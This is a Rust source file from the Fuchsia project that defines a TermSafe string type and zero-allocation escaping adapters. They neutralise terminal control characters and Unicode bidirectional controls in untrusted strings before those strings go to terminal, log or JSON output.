// Copyright 2026 The Fuchsia Authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

//! Safe string types and zero-allocation escaping helpers for terminal, log, JSON, and DOT output.
//!
//! Untrusted strings originating from target devices, network packets, or external metadata can
//! contain terminal control characters (C0 `U+0000..=U+001F`, DEL `U+007F`, C1 `U+0080..=U+009F`)
//! or Unicode `Bidi_Control` characters (`U+061C`, `U+200E..=U+200F`, `U+202A..=U+202E`,
//! `U+2066..=U+2069`) that manipulate terminal state, forge output lines, or visually reorder text.
//!
//! Key utilities:
//! - [`TermSafe`]: validated or sanitized owned string guaranteed free of terminal-unsafe chars.
//! - [`EscapedStr`], [`EscapedBytes`], [`EscapedDisplay`], [`DebugEscaped`]: lazy [`Display`]
//!   adapters that stream unpadded output without heap allocation for strings, lossy UTF-8 byte
//!   slices, and arbitrary `Display` values in human output and hot log paths.
//! - [`escape_multiline`], [`escape_multiline_with_separator`], [`EscapedMultiline`]: multi-line
//!   terminal escaping that preserves (or indents) intentional `'\n'` line breaks.
//! - [`escape_json_control_chars`], [`EscapedJson`]: RFC 8259-preserving terminal escaping for
//!   already-serialized JSON printed to a terminal.
//! - [`DotSafe`]: Graphviz DOT string literal escaping and validation.

use serde::{Deserialize, Deserializer, Serialize, Serializer};
use std::borrow::{Borrow, Cow};
use std::convert::AsRef;
use std::error::Error;
use std::ffi::OsStr;
use std::fmt::{self, Debug, Display, Formatter, Write as _};
use std::ops::Deref;
use std::path::{Path, PathBuf};
use std::str::FromStr;

/// Extra capacity reserved when escaping strings so common escape expansions (e.g., `\u{1b}`)
/// avoid immediate reallocation.
const EXTRA_ESCAPE_CAPACITY: usize = 32;

/// Returns `true` if `c` is an ASCII/Unicode control character.
///
/// This checks for both C0 (U+0000..=U+001F) and C1 (U+0080..=U+009F) control codes
/// as well as DEL (U+007F).
///
/// For terminal-output safety checks that also catch Unicode `Bidi_Control` characters
/// (matching [`TermSafe`]), use [`is_term_unsafe_character`] instead.
#[inline]
pub const fn is_control_character(c: char) -> bool {
    c.is_control()
}

/// Returns `true` if `s` contains any control characters ([`is_control_character`]).
///
/// For terminal-output safety checks that also catch Unicode `Bidi_Control` characters
/// (matching [`TermSafe`]), use [`contains_term_unsafe_characters`] instead.
#[inline]
pub fn contains_control_characters(s: &str) -> bool {
    s.chars().any(is_control_character)
}

/// Returns `true` if `c` is a Unicode `Bidi_Control` character.
///
/// Matches all 12 code points with the Unicode `Bidi_Control` property:
/// - Directional marks: ALM (`U+061C`), LRM (`U+200E`), RLM (`U+200F`)
/// - Explicit embeddings and overrides: LRE (`U+202A`), RLE (`U+202B`), PDF (`U+202C`),
///   LRO (`U+202D`), RLO (`U+202E`)
/// - Explicit isolates: LRI (`U+2066`), RLI (`U+2067`), FSI (`U+2068`), PDI (`U+2069`)
#[inline]
pub const fn is_bidi_control(c: char) -> bool {
    matches!(
        c,
        '\u{061C}' | '\u{200E}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
    )
}

/// Returns `true` if `c` is unsafe to emit verbatim to a terminal.
///
/// Matches ASCII/Unicode control characters ([`is_control_character`]: C0 `U+0000..=U+001F`,
/// DEL `U+007F`, C1 `U+0080..=U+009F`) and Unicode `Bidi_Control` characters
/// ([`is_bidi_control`]: directional overrides, embeddings, isolates, and marks) that can
/// manipulate terminal state or visually reorder output.
#[inline]
pub const fn is_term_unsafe_character(c: char) -> bool {
    is_control_character(c) || is_bidi_control(c)
}

/// Returns `true` if `s` contains any characters unsafe to emit verbatim to a terminal.
#[inline]
pub fn contains_term_unsafe_characters(s: &str) -> bool {
    find_term_unsafe_character(s).is_some()
}

/// Finds the first terminal-unsafe character in `s`, returning its byte index and character.
#[inline]
fn find_term_unsafe_character(s: &str) -> Option<ControlCharError> {
    s.char_indices()
        .find(|(_, c)| is_term_unsafe_character(*c))
        .map(|(byte_index, character)| ControlCharError { byte_index, character })
}

/// An error indicating that an unsafe terminal character (a control character or Unicode
/// `Bidi_Control` character) was found in a string when constructing a [`TermSafe`].
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ControlCharError {
    /// The byte index in the string where the first unsafe character was encountered.
    pub byte_index: usize,
    /// The unsafe character that was encountered.
    pub character: char,
}

impl ControlCharError {
    /// Returns the byte index where the unsafe terminal character occurred.
    pub fn byte_index(&self) -> usize {
        self.byte_index
    }

    /// Returns the unsafe terminal character that caused the failure.
    pub fn character(&self) -> char {
        self.character
    }
}

impl Display for ControlCharError {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        let kind = if is_bidi_control(self.character) {
            "bidirectional control character"
        } else {
            "control character"
        };
        write!(
            f,
            "string contains {} {:?} (U+{:04X}) at byte index {}",
            kind, self.character, self.character as u32, self.byte_index
        )
    }
}

impl Error for ControlCharError {}

/// A safe string type that prevents terminal control and bidirectional reordering injection attacks.
///
/// Terminal emulators interpret certain ASCII and Unicode control characters
/// (such as `ESC`, `CR`, `LF`, `BEL`, `BS`, and C1 controls) as commands to modify
/// terminal state, and interpret Unicode `Bidi_Control` characters (such as `RLO`
/// `U+202E` and directional isolates `U+2066..=U+2069`) to visually reorder text.
/// These characters can change text formatting and colors, move the cursor, overwrite
/// earlier lines, clear the screen, trigger terminal operating system commands (OSC),
/// or disguise output.
///
/// When untrusted strings (such as target names, device serial numbers, log messages,
/// or network metadata) are printed to the terminal, malicious or malformed inputs
/// containing these characters could alter terminal display or disguise output.
#[derive(Clone, Default, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct TermSafe(String);

impl TermSafe {
    /// Constructs a `TermSafe` by replacing all terminal-unsafe characters with
    /// ([`char::REPLACEMENT_CHARACTER`] / `\u{FFFD}`).
    ///
    /// Reuses the existing allocation when `s` is [`Cow::Owned`] and contains no unsafe characters.
    pub fn from_cow_lossy(s: Cow<'_, str>) -> Self {
        let mut remaining = &*s;
        if let Some(mut error) = find_term_unsafe_character(remaining) {
            let mut out = String::with_capacity(s.len().saturating_add(EXTRA_ESCAPE_CAPACITY));
            loop {
                out.push_str(&remaining[..error.byte_index]);
                out.push(char::REPLACEMENT_CHARACTER);
                remaining = &remaining[error.byte_index + error.character.len_utf8()..];
                match find_term_unsafe_character(remaining) {
                    Some(next_error) => error = next_error,
                    None => {
                        out.push_str(remaining);
                        break;
                    }
                }
            }
            Self(out)
        } else {
            Self(s.into_owned())
        }
    }

    /// Constructs a `TermSafe` by replacing all terminal-unsafe characters with
    /// ([`char::REPLACEMENT_CHARACTER`] / `\u{FFFD}`).
    pub fn from_str_lossy(s: impl AsRef<str>) -> Self {
        Self::from_cow_lossy(Cow::Borrowed(s.as_ref()))
    }

    /// Constructs a `TermSafe` by escaping all terminal-unsafe characters with
    /// [`char::escape_default`].
    ///
    /// Reuses the existing allocation when `s` is [`Cow::Owned`] and contains no unsafe characters.
    pub fn from_cow_escaped(s: Cow<'_, str>) -> Self {
        let remaining = &*s;
        if let Some(error) = find_term_unsafe_character(remaining) {
            Self(escape_str_from_first_error(remaining, error))
        } else {
            Self(s.into_owned())
        }
    }

    /// Constructs a `TermSafe` by escaping all terminal-unsafe characters with
    /// [`char::escape_default`].
    pub fn from_str_escaped(s: impl AsRef<str>) -> Self {
        Self::from_cow_escaped(Cow::Borrowed(s.as_ref()))
    }

    /// Escapes terminal-unsafe characters with [`char::escape_default`], borrowing `s` directly
    /// without allocating when it contains no unsafe characters.
    pub fn escape_cow(s: &str) -> Cow<'_, str> {
        if let Some(error) = find_term_unsafe_character(s) {
            Cow::Owned(escape_str_from_first_error(s, error))
        } else {
            Cow::Borrowed(s)
        }
    }

    /// Returns a lazy [`Display`] adapter that escapes terminal-unsafe characters in `s` with
    /// [`char::escape_default`] as it writes to the formatter.
    ///
    /// Unpadded formatting streams directly without allocating. Specifying a format width or
    /// precision allocates a temporary `String` only when escaping is required.
    #[inline]
    pub const fn display_escaped(s: &str) -> EscapedStr<'_> {
        EscapedStr::new(s)
    }

    /// Returns a lazy [`Display`] adapter for potentially non-UTF-8 byte slices.
    ///
    /// Invalid UTF-8 sequences are replaced with [`char::REPLACEMENT_CHARACTER`] (`\u{FFFD}`)
    /// following standard lossy UTF-8 decoding, and terminal-unsafe characters in valid UTF-8
    /// chunks are escaped via [`char::escape_default`].
    ///
    /// Unpadded formatting streams directly without allocating. Specifying a format width or
    /// precision allocates a temporary `String` only when the slice contains invalid UTF-8 or
    /// terminal-unsafe characters.
    #[inline]
    pub const fn display_escaped_bytes(bytes: &[u8]) -> EscapedBytes<'_> {
        EscapedBytes::new(bytes)
    }

    /// Returns a lazy [`Display`] adapter that streams any `T: Display` while escaping
    /// terminal-unsafe characters via [`char::escape_default`].
    ///
    /// Unpadded formatting streams directly without allocating. Specifying a format width or
    /// precision buffers into a temporary `String` before padding.
    #[inline]
    pub const fn display_escaped_value<T: Display>(value: T) -> EscapedDisplay<T> {
        EscapedDisplay::new(value)
    }

    /// Returns a slice referencing the contained string.
    pub fn as_str(&self) -> &str {
        &self.0
    }

    /// Returns the contained string.
    pub fn into_inner(self) -> String {
        self.0
    }
}

/// Escapes `s` starting from a known first unsafe character, copying clean spans in bulk.
fn escape_str_from_first_error(mut remaining: &str, mut error: ControlCharError) -> String {
    let mut out = String::with_capacity(remaining.len().saturating_add(EXTRA_ESCAPE_CAPACITY));
    loop {
        out.push_str(&remaining[..error.byte_index]);
        out.extend(error.character.escape_default());
        remaining = &remaining[error.byte_index + error.character.len_utf8()..];
        match find_term_unsafe_character(remaining) {
            Some(next_error) => error = next_error,
            None => {
                out.push_str(remaining);
                return out;
            }
        }
    }
}

fn write_escaped_str_unpadded(f: &mut impl fmt::Write, mut remaining: &str) -> fmt::Result {
    while let Some(error) = find_term_unsafe_character(remaining) {
        if error.byte_index > 0 {
            f.write_str(&remaining[..error.byte_index])?;
        }
        for esc in error.character.escape_default() {
            f.write_char(esc)?;
        }
        remaining = &remaining[error.byte_index + error.character.len_utf8()..];
    }
    if !remaining.is_empty() {
        f.write_str(remaining)?;
    }
    Ok(())
}

fn write_escaped_bytes_unpadded(f: &mut impl fmt::Write, bytes: &[u8]) -> fmt::Result {
    for chunk in bytes.utf8_chunks() {
        write_escaped_str_unpadded(f, chunk.valid())?;
        if !chunk.invalid().is_empty() {
            f.write_char(char::REPLACEMENT_CHARACTER)?;
        }
    }
    Ok(())
}

#[inline]
fn needs_multiline_escape(c: char, replace_newlines: bool) -> bool {
    if c == '\n' { replace_newlines } else { is_term_unsafe_character(c) }
}

fn escape_multiline_from_first(
    mut remaining: &str,
    mut byte_index: usize,
    mut character: char,
    newline_separator: &str,
    replace_newlines: bool,
) -> String {
    let mut out = String::with_capacity(remaining.len().saturating_add(EXTRA_ESCAPE_CAPACITY));
    loop {
        out.push_str(&remaining[..byte_index]);
        if character == '\n' {
            out.push_str(newline_separator);
        } else {
            out.extend(character.escape_default());
        }
        remaining = &remaining[byte_index + character.len_utf8()..];
        match remaining.char_indices().find(|(_, c)| needs_multiline_escape(*c, replace_newlines)) {
            Some((next_idx, next_char)) => {
                byte_index = next_idx;
                character = next_char;
            }
            None => {
                out.push_str(remaining);
                return out;
            }
        }
    }
}

fn write_escaped_multiline_unpadded(
    f: &mut impl fmt::Write,
    mut remaining: &str,
    newline_separator: &str,
) -> fmt::Result {
    let replace_newlines = newline_separator != "\n";
    while let Some((byte_index, character)) =
        remaining.char_indices().find(|(_, c)| needs_multiline_escape(*c, replace_newlines))
    {
        if byte_index > 0 {
            f.write_str(&remaining[..byte_index])?;
        }
        if character == '\n' {
            f.write_str(newline_separator)?;
        } else {
            for esc in character.escape_default() {
                f.write_char(esc)?;
            }
        }
        remaining = &remaining[byte_index + character.len_utf8()..];
    }
    if !remaining.is_empty() {
        f.write_str(remaining)?;
    }
    Ok(())
}

/// Minimal RFC 8259 JSON string-literal state machine used when sanitizing already-serialized JSON
/// for terminal output.
#[derive(Clone, Copy, Default)]
struct JsonStringState {
    in_string: bool,
    backslash_escaped: bool,
}

#[derive(Clone, Copy)]
enum JsonRewrite {
    /// Emit RFC 8259 `\uXXXX` UTF-16 escape sequence(s) for `c`.
    UnicodeEscape(char),
    /// Drop `'\r'` when immediately followed by `'\n'` outside a JSON string (CRLF -> LF).
    DropCr,
    /// Replace bare `'\r'` outside a JSON string with `' '` to prevent CR line overwrites.
    Space,
}

impl JsonStringState {
    #[inline]
    fn step(&mut self, json: &str, byte_index: usize, c: char) -> Option<JsonRewrite> {
        if self.in_string {
            if self.backslash_escaped {
                self.backslash_escaped = false;
            } else if c == '\\' {
                self.backslash_escaped = true;
            } else if c == '"' {
                self.in_string = false;
            }
            // Inside a JSON string, escape every terminal-unsafe char (including raw `\r`, `\n`,
            // `\t`, other C0, DEL, C1, and Unicode `Bidi_Control`).
            if is_term_unsafe_character(c) { Some(JsonRewrite::UnicodeEscape(c)) } else { None }
        } else if c == '"' {
            self.in_string = true;
            None
        } else if c == '\r' {
            if json.as_bytes().get(byte_index + 1) == Some(&b'\n') {
                Some(JsonRewrite::DropCr)
            } else {
                Some(JsonRewrite::Space)
            }
        } else if !matches!(c, '\t' | '\n') && is_term_unsafe_character(c) {
            Some(JsonRewrite::UnicodeEscape(c))
        } else {
            None
        }
    }
}

const HEX_LOWER: &[u8; 16] = b"0123456789abcdef";

#[inline]
fn write_json_utf16_escape(w: &mut impl fmt::Write, c: char) -> fmt::Result {
    let mut utf16 = [0u16; 2];
    for &unit in c.encode_utf16(&mut utf16).iter() {
        w.write_str("\\u")?;
        w.write_char(HEX_LOWER[((unit >> 12) & 0xf) as usize] as char)?;
        w.write_char(HEX_LOWER[((unit >> 8) & 0xf) as usize] as char)?;
        w.write_char(HEX_LOWER[((unit >> 4) & 0xf) as usize] as char)?;
        w.write_char(HEX_LOWER[(unit & 0xf) as usize] as char)?;
    }
    Ok(())
}

fn write_escaped_json_unpadded(f: &mut impl fmt::Write, json: &str) -> fmt::Result {
    let mut state = JsonStringState::default();
    let mut clean_start = 0usize;
    for (byte_index, ch) in json.char_indices() {
        if let Some(rewrite) = state.step(json, byte_index, ch) {
            if byte_index > clean_start {
                f.write_str(&json[clean_start..byte_index])?;
            }
            match rewrite {
                JsonRewrite::UnicodeEscape(c) => write_json_utf16_escape(f, c)?,
                JsonRewrite::DropCr => {}
                JsonRewrite::Space => f.write_char(' ')?,
            }
            clean_start = byte_index + ch.len_utf8();
        }
    }
    if clean_start < json.len() {
        f.write_str(&json[clean_start..])?;
    }
    Ok(())
}

/// Returns `true` if `c` is a printable ASCII byte that `<str as Debug>` leaves verbatim.
#[inline]
const fn is_clean_debug_ascii(c: char) -> bool {
    c.is_ascii() && (c as u8) >= 0x20 && (c as u8) <= 0x7e && c != '"' && c != '\\'
}

fn write_escaped_display_unpadded<T: Display>(
    w: &mut impl fmt::Write,
    value: &T,
    alternate: bool,
) -> fmt::Result {
    struct EscapeTermWriter<'a, W: fmt::Write>(&'a mut W);

    impl<W: fmt::Write> fmt::Write for EscapeTermWriter<'_, W> {
        fn write_str(&mut self, s: &str) -> fmt::Result {
            write_escaped_str_unpadded(self.0, s)
        }
    }

    if alternate {
        write!(EscapeTermWriter(w), "{:#}", value)
    } else {
        write!(EscapeTermWriter(w), "{}", value)
    }
}

fn write_debug_escaped_unpadded<T: Display>(
    w: &mut impl fmt::Write,
    value: &T,
    alternate: bool,
) -> fmt::Result {
    struct EscapeDebugWriter<'a, W: fmt::Write>(&'a mut W);

    impl<W: fmt::Write> fmt::Write for EscapeDebugWriter<'_, W> {
        fn write_str(&mut self, mut remaining: &str) -> fmt::Result {
            while let Some((byte_index, ch)) =
                remaining.char_indices().find(|(_, c)| !is_clean_debug_ascii(*c))
            {
                if byte_index > 0 {
                    self.0.write_str(&remaining[..byte_index])?;
                }
                if is_bidi_control(ch) {
                    for esc in ch.escape_default() {
                        self.0.write_char(esc)?;
                    }
                } else {
                    // Single quote (`0x27`) is handled by `is_clean_debug_ascii` above, matching
                    // `<str as Debug>` without needing a special case here.
                    for esc in ch.escape_debug() {
                        self.0.write_char(esc)?;
                    }
                }
                remaining = &remaining[byte_index + ch.len_utf8()..];
            }
            if !remaining.is_empty() {
                self.0.write_str(remaining)?;
            }
            Ok(())
        }
    }

    w.write_char('"')?;
    if alternate {
        write!(EscapeDebugWriter(w), "{:#}", value)?;
    } else {
        write!(EscapeDebugWriter(w), "{}", value)?;
    }
    w.write_char('"')
}

/// A lazy [`Display`] adapter for `&str` that escapes terminal-unsafe characters
/// ([`is_term_unsafe_character`]) with [`char::escape_default`].
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision allocates a temporary `String` only when escaping is required.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
pub struct EscapedStr<'a>(&'a str);

impl<'a> EscapedStr<'a> {
    /// Creates an [`EscapedStr`] wrapping `s`.
    #[inline]
    pub const fn new(s: &'a str) -> Self {
        Self(s)
    }
}

impl Display for EscapedStr<'_> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_escaped_str_unpadded(f, self.0)
        } else {
            match TermSafe::escape_cow(self.0) {
                Cow::Borrowed(s) => f.pad(s),
                Cow::Owned(s) => f.pad(&s),
            }
        }
    }
}

/// A lazy [`Display`] adapter for potentially non-UTF-8 byte slices.
///
/// Invalid UTF-8 sequences are formatted as [`char::REPLACEMENT_CHARACTER`] (`\u{FFFD}`) and
/// terminal-unsafe characters in valid UTF-8 chunks are escaped via [`char::escape_default`].
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision allocates a temporary `String` only when the slice contains invalid UTF-8 or
/// terminal-unsafe characters.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
pub struct EscapedBytes<'a>(&'a [u8]);

impl<'a> EscapedBytes<'a> {
    /// Creates an [`EscapedBytes`] wrapping `bytes`.
    #[inline]
    pub const fn new(bytes: &'a [u8]) -> Self {
        Self(bytes)
    }
}

impl Display for EscapedBytes<'_> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_escaped_bytes_unpadded(f, self.0)
        } else if let Ok(s) = std::str::from_utf8(self.0) {
            Display::fmt(&EscapedStr::new(s), f)
        } else {
            let mut escaped =
                String::with_capacity(self.0.len().saturating_add(EXTRA_ESCAPE_CAPACITY));
            write_escaped_bytes_unpadded(&mut escaped, self.0)?;
            f.pad(&escaped)
        }
    }
}

/// A lazy [`Display`] wrapper that streams any `T: Display` while escaping terminal-unsafe
/// characters ([`is_term_unsafe_character`]) via [`char::escape_default`].
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision buffers the escaped output into a temporary `String` before padding. The alternate
/// flag (`{:#}`) is forwarded to `T::fmt`.
#[derive(Clone, Copy)]
pub struct EscapedDisplay<T>(T);

impl<T> EscapedDisplay<T> {
    /// Wraps `value` so formatting it lazily escapes terminal-unsafe characters.
    #[inline]
    pub const fn new(value: T) -> Self {
        Self(value)
    }
}

impl<T: Display> Display for EscapedDisplay<T> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_escaped_display_unpadded(f, &self.0, f.alternate())
        } else {
            let mut escaped = String::new();
            write_escaped_display_unpadded(&mut escaped, &self.0, f.alternate())?;
            f.pad(&escaped)
        }
    }
}

impl<T: Display> Debug for EscapedDisplay<T> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        f.write_str("EscapedDisplay(")?;
        write_debug_escaped_unpadded(f, &self.0, false)?;
        f.write_char(')')
    }
}

/// A lazy [`Display`] wrapper that formats any `T: Display` using Rust `str::Debug`-style
/// escaping surrounded by double quotes (`"..."`).
///
/// Formatting always invokes `T`'s [`Display`] implementation rather than [`Debug`], so it can
/// safely quote types whose `Display` emits raw wire bytes or whose manual `Debug` does not escape
/// control characters. Escaping runs only when [`Display::fmt`] is invoked, avoiding eager heap
/// allocations in lazily filtered log paths (such as `log::debug!` / `log::trace!` in `ffx`).
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision buffers the quoted output into a temporary `String` before padding. The alternate
/// flag (`{:#}`) is forwarded to `T::fmt`.
///
/// Control characters, Unicode `Bidi_Control` characters, double quotes (`"`), and backslashes
/// (`\`) are escaped, while single quotes (`'`) remain unescaped to match [`str`]'s [`Debug`]
/// formatting.
#[derive(Clone, Copy)]
pub struct DebugEscaped<T>(T);

impl<T> DebugEscaped<T> {
    /// Wraps a `T: Display` value for lazy `str::Debug`-style quoted escaping.
    #[inline]
    pub const fn new(value: T) -> Self {
        Self(value)
    }
}

impl<T: Display> Display for DebugEscaped<T> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_debug_escaped_unpadded(f, &self.0, f.alternate())
        } else {
            let mut escaped = String::new();
            write_debug_escaped_unpadded(&mut escaped, &self.0, f.alternate())?;
            f.pad(&escaped)
        }
    }
}

impl<T: Display> Debug for DebugEscaped<T> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        f.write_str("DebugEscaped(")?;
        write_debug_escaped_unpadded(f, &self.0, false)?;
        f.write_char(')')
    }
}

/// A lazy [`Display`] adapter for multi-line terminal output.
///
/// Preserves intentional `'\n'` line breaks (optionally replacing each `'\n'` with a trusted
/// host-authored separator such as `"\n\t"` for indented continuation lines) while escaping all
/// other terminal-unsafe characters via [`char::escape_default`].
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision allocates a temporary `String` only when escaping or newline replacement is required.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
pub struct EscapedMultiline<'a> {
    input: &'a str,
    newline_separator: &'a str,
}

impl<'a> EscapedMultiline<'a> {
    /// Creates an [`EscapedMultiline`] that preserves `'\n'` verbatim and escapes all other
    /// terminal-unsafe characters.
    #[inline]
    pub const fn new(input: &'a str) -> Self {
        Self { input, newline_separator: "\n" }
    }

    /// Creates an [`EscapedMultiline`] that replaces each `'\n'` with `newline_separator` (e.g.,
    /// `"\n\t"`) and escapes all other terminal-unsafe characters.
    ///
    /// `newline_separator` is written verbatim and must be a trusted host-authored string.
    #[inline]
    pub const fn with_separator(input: &'a str, newline_separator: &'a str) -> Self {
        Self { input, newline_separator }
    }
}

impl Display for EscapedMultiline<'_> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_escaped_multiline_unpadded(f, self.input, self.newline_separator)
        } else {
            match escape_multiline_with_separator(self.input, self.newline_separator) {
                Cow::Borrowed(s) => f.pad(s),
                Cow::Owned(s) => f.pad(&s),
            }
        }
    }
}

/// Escapes all terminal-unsafe characters other than `'\n'` with [`char::escape_default`].
///
/// Returns [`Cow::Borrowed`] without allocating when `s` contains no disallowed characters.
pub fn escape_multiline(s: &str) -> Cow<'_, str> {
    escape_multiline_with_separator(s, "\n")
}

/// Escapes all terminal-unsafe characters other than `'\n'` with [`char::escape_default`],
/// replacing each `'\n'` with `newline_separator` (for example `"\n\t"` so continuation lines
/// remain indented and cannot forge column-0 status markers).
///
/// `newline_separator` is written verbatim and must be a trusted host-authored string. Returns
/// [`Cow::Borrowed`] without allocating when no characters require escaping or replacement.
pub fn escape_multiline_with_separator<'a>(s: &'a str, newline_separator: &str) -> Cow<'a, str> {
    let replace_newlines = newline_separator != "\n";
    let Some((byte_index, character)) =
        s.char_indices().find(|(_, c)| needs_multiline_escape(*c, replace_newlines))
    else {
        return Cow::Borrowed(s);
    };
    Cow::Owned(escape_multiline_from_first(
        s,
        byte_index,
        character,
        newline_separator,
        replace_newlines,
    ))
}

/// A lazy [`Display`] adapter that sanitizes terminal-unsafe characters in already-serialized JSON
/// text while preserving valid RFC 8259 JSON syntax.
///
/// See [`escape_json_control_chars`] for escaping and whitespace normalization details.
///
/// Unpadded formatting streams directly without allocating. Specifying a format width or
/// precision allocates a temporary `String` only when escaping or `'\r'` normalization is required.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
pub struct EscapedJson<'a>(&'a str);

impl<'a> EscapedJson<'a> {
    /// Creates an [`EscapedJson`] wrapping already-serialized JSON text.
    #[inline]
    pub const fn new(json: &'a str) -> Self {
        Self(json)
    }
}

impl Display for EscapedJson<'_> {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        if f.width().is_none() && f.precision().is_none() {
            write_escaped_json_unpadded(f, self.0)
        } else {
            match escape_json_control_chars(self.0) {
                Cow::Borrowed(s) => f.pad(s),
                Cow::Owned(s) => f.pad(&s),
            }
        }
    }
}

/// Sanitizes terminal-unsafe characters in already-serialized JSON text while preserving valid
/// RFC 8259 JSON syntax.
///
/// - Inside JSON string literals, every terminal-unsafe character (all C0 `U+0000..=U+001F`
///   including raw `'\r'`, `'\n'`, and `'\t'`, DEL `U+007F`, C1 `U+0080..=U+009F`, and Unicode
///   `Bidi_Control` characters) is encoded as RFC 8259 `\uXXXX` UTF-16 escape sequences.
/// - Outside JSON string literals, `' '`, `'\t'`, and `'\n'` are preserved verbatim; `"\r\n"` is
///   normalized to `"\n"` and bare `'\r'` is replaced with `' '` so untrusted JSON cannot
///   overwrite earlier terminal text on the same line; any other terminal-unsafe characters are
///   encoded as `\uXXXX`.
///
/// Printable UTF-8 is preserved verbatim. Returns [`Cow::Borrowed`] without allocating when `json`
/// requires no escaping or `'\r'` normalization.
pub fn escape_json_control_chars(json: &str) -> Cow<'_, str> {
    let mut state = JsonStringState::default();
    let mut out: Option<String> = None;
    let mut clean_start = 0usize;
    for (byte_index, ch) in json.char_indices() {
        if let Some(rewrite) = state.step(json, byte_index, ch) {
            let buf = out.get_or_insert_with(|| {
                String::with_capacity(json.len().saturating_add(EXTRA_ESCAPE_CAPACITY))
            });
            buf.push_str(&json[clean_start..byte_index]);
            match rewrite {
                JsonRewrite::UnicodeEscape(c) => {
                    write_json_utf16_escape(buf, c).expect("writing to String is infallible");
                }
                JsonRewrite::DropCr => {}
                JsonRewrite::Space => buf.push(' '),
            }
            clean_start = byte_index + ch.len_utf8();
        }
    }
    match out {
        Some(mut buf) => {
            buf.push_str(&json[clean_start..]);
            Cow::Owned(buf)
        }
        None => Cow::Borrowed(json),
    }
}

impl Deref for TermSafe {
    type Target = str;

    fn deref(&self) -> &Self::Target {
        &self.0
    }
}

impl AsRef<str> for TermSafe {
    fn as_ref(&self) -> &str {
        &self.0
    }
}

impl AsRef<Path> for TermSafe {
    fn as_ref(&self) -> &Path {
        Path::new(&self.0)
    }
}

impl AsRef<OsStr> for TermSafe {
    fn as_ref(&self) -> &OsStr {
        OsStr::new(&self.0)
    }
}

impl AsRef<[u8]> for TermSafe {
    fn as_ref(&self) -> &[u8] {
        self.0.as_bytes()
    }
}

impl Borrow<str> for TermSafe {
    fn borrow(&self) -> &str {
        &self.0
    }
}

impl Display for TermSafe {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        Display::fmt(&self.0, f)
    }
}

impl Debug for TermSafe {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        f.debug_tuple("TermSafe").field(&self.0).finish()
    }
}

impl From<TermSafe> for String {
    fn from(safe_string: TermSafe) -> Self {
        safe_string.0
    }
}

impl From<TermSafe> for Box<str> {
    fn from(safe_string: TermSafe) -> Self {
        safe_string.0.into_boxed_str()
    }
}

impl From<TermSafe> for Vec<u8> {
    fn from(safe_string: TermSafe) -> Self {
        safe_string.0.into_bytes()
    }
}

impl From<TermSafe> for PathBuf {
    fn from(safe_string: TermSafe) -> Self {
        PathBuf::from(safe_string.0)
    }
}

impl<'a> From<TermSafe> for Cow<'a, str> {
    fn from(safe_string: TermSafe) -> Self {
        Cow::Owned(safe_string.0)
    }
}

impl<'a> From<&'a TermSafe> for Cow<'a, str> {
    fn from(safe_string: &'a TermSafe) -> Self {
        Cow::Borrowed(safe_string.as_str())
    }
}

impl TryFrom<&str> for TermSafe {
    type Error = ControlCharError;

    fn try_from(s: &str) -> Result<Self, Self::Error> {
        if let Some(error) = find_term_unsafe_character(s) {
            Err(error)
        } else {
            Ok(Self(s.to_owned()))
        }
    }
}

impl TryFrom<String> for TermSafe {
    type Error = ControlCharError;

    fn try_from(s: String) -> Result<Self, Self::Error> {
        if let Some(error) = find_term_unsafe_character(&s) { Err(error) } else { Ok(Self(s)) }
    }
}

impl TryFrom<Cow<'_, str>> for TermSafe {
    type Error = ControlCharError;

    fn try_from(s: Cow<'_, str>) -> Result<Self, Self::Error> {
        if let Some(error) = find_term_unsafe_character(&s) {
            Err(error)
        } else {
            Ok(Self(s.into_owned()))
        }
    }
}

impl TryFrom<Box<str>> for TermSafe {
    type Error = ControlCharError;

    fn try_from(s: Box<str>) -> Result<Self, Self::Error> {
        if let Some(error) = find_term_unsafe_character(&s) {
            Err(error)
        } else {
            Ok(Self(s.into_string()))
        }
    }
}

impl FromStr for TermSafe {
    type Err = ControlCharError;

    fn from_str(s: &str) -> Result<Self, Self::Err> {
        Self::try_from(s)
    }
}

impl PartialEq<str> for TermSafe {
    fn eq(&self, other: &str) -> bool {
        self.0 == other
    }
}

impl PartialEq<&str> for TermSafe {
    fn eq(&self, other: &&str) -> bool {
        self.0 == *other
    }
}

impl PartialEq<String> for TermSafe {
    fn eq(&self, other: &String) -> bool {
        &self.0 == other
    }
}

impl PartialEq<TermSafe> for str {
    fn eq(&self, other: &TermSafe) -> bool {
        self == &other.0
    }
}

impl PartialEq<TermSafe> for &str {
    fn eq(&self, other: &TermSafe) -> bool {
        *self == &other.0
    }
}

impl PartialEq<TermSafe> for String {
    fn eq(&self, other: &TermSafe) -> bool {
        self == &other.0
    }
}

